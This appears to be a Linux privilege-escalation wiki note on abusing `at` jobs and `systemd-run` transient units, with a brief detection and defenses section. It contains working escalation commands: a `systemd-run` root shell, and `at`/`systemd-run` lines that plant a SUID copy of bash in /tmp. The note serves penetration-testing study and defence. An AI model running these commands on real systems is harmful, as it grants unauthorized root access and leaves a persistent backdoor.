# At and systemd-run Jobs

Cron is not the only scheduler on a Linux host: the `at`/`batch` one-shot queue and `systemd-run` transient units both execute commands later, and both are privilege-escalation surfaces — as a target (a root-scheduled `at` job whose script you can write) and as a tool (running your own command as root when you already hold a suitable capability). This note covers the schedulers that sit alongside [cron and systemd timers](Cron-Jobs-and-Systemd-Timers.md).

## Enumerate scheduled one-shot jobs

```bash
# 'at' queue and its spool
atq
ls -la /var/spool/cron/atjobs/ /var/spool/at/ 2>/dev/null
# systemd transient timers/units created at runtime
systemctl list-timers --all
systemctl list-units --type=service --state=running | grep -i run-
```

A root `at` job that runs a script in a writable directory is exploitable exactly like a writable cron script — plant your payload and wait ([Cron (File Overwrite)](Cron-(File-Overwrite).md)).

## systemd-run as an escalation tool

If you can run `systemctl`/`systemd-run` as root (e.g. via a sudo rule or `CAP_SYS_ADMIN`), you can execute any command as root as a transient unit — a frequent GTFOBins-style sudo escape:

```bash
# sudo allows systemctl / systemd-run:
sudo systemd-run -t /bin/bash          # interactive root shell as a transient unit
sudo systemd-run --uid=0 /bin/sh -c 'cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash'
```

Even `systemctl` alone can be abused: a writable/attacker-defined unit + `sudo systemctl start` runs its `ExecStart` as root — see [Systemd and Systemd Timers](Systemd-and-Systemd-Timers.md).

## `at` as an escalation tool

If `at` is permitted (via sudo or an `at.allow` entry) it queues a command for the `atd` daemon (root) to run:

```bash
echo 'cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash' | at now + 1 min
```

## Detection and defenses

- **Detection:** `at`/`systemd-run` invocations by unprivileged users, transient units with unusual `ExecStart`, new atjobs in the spool.
- **Defenses:** restrict `at` with `/etc/at.deny`/`at.allow`; do not grant `systemctl`/`systemd-run` via sudo; keep unit files and cron/at directories root-owned.

## Related
- [Cron Jobs and Systemd Timers](Cron-Jobs-and-Systemd-Timers.md) — folder hub for scheduled-task escalation
- [Systemd and Systemd Timers](Systemd-and-Systemd-Timers.md) — unit/timer abuse in depth
- [Cron (File Overwrite)](Cron-(File-Overwrite).md) — the writable-scheduled-script payoff
- [Sudo Privilege Escalation](../SUDO-Privilege-Escalation/Sudo-Privilege-Escalation.md) — sudo rules that expose these schedulers
- [Linux Privilege Escalation](../README.md) — module MOC
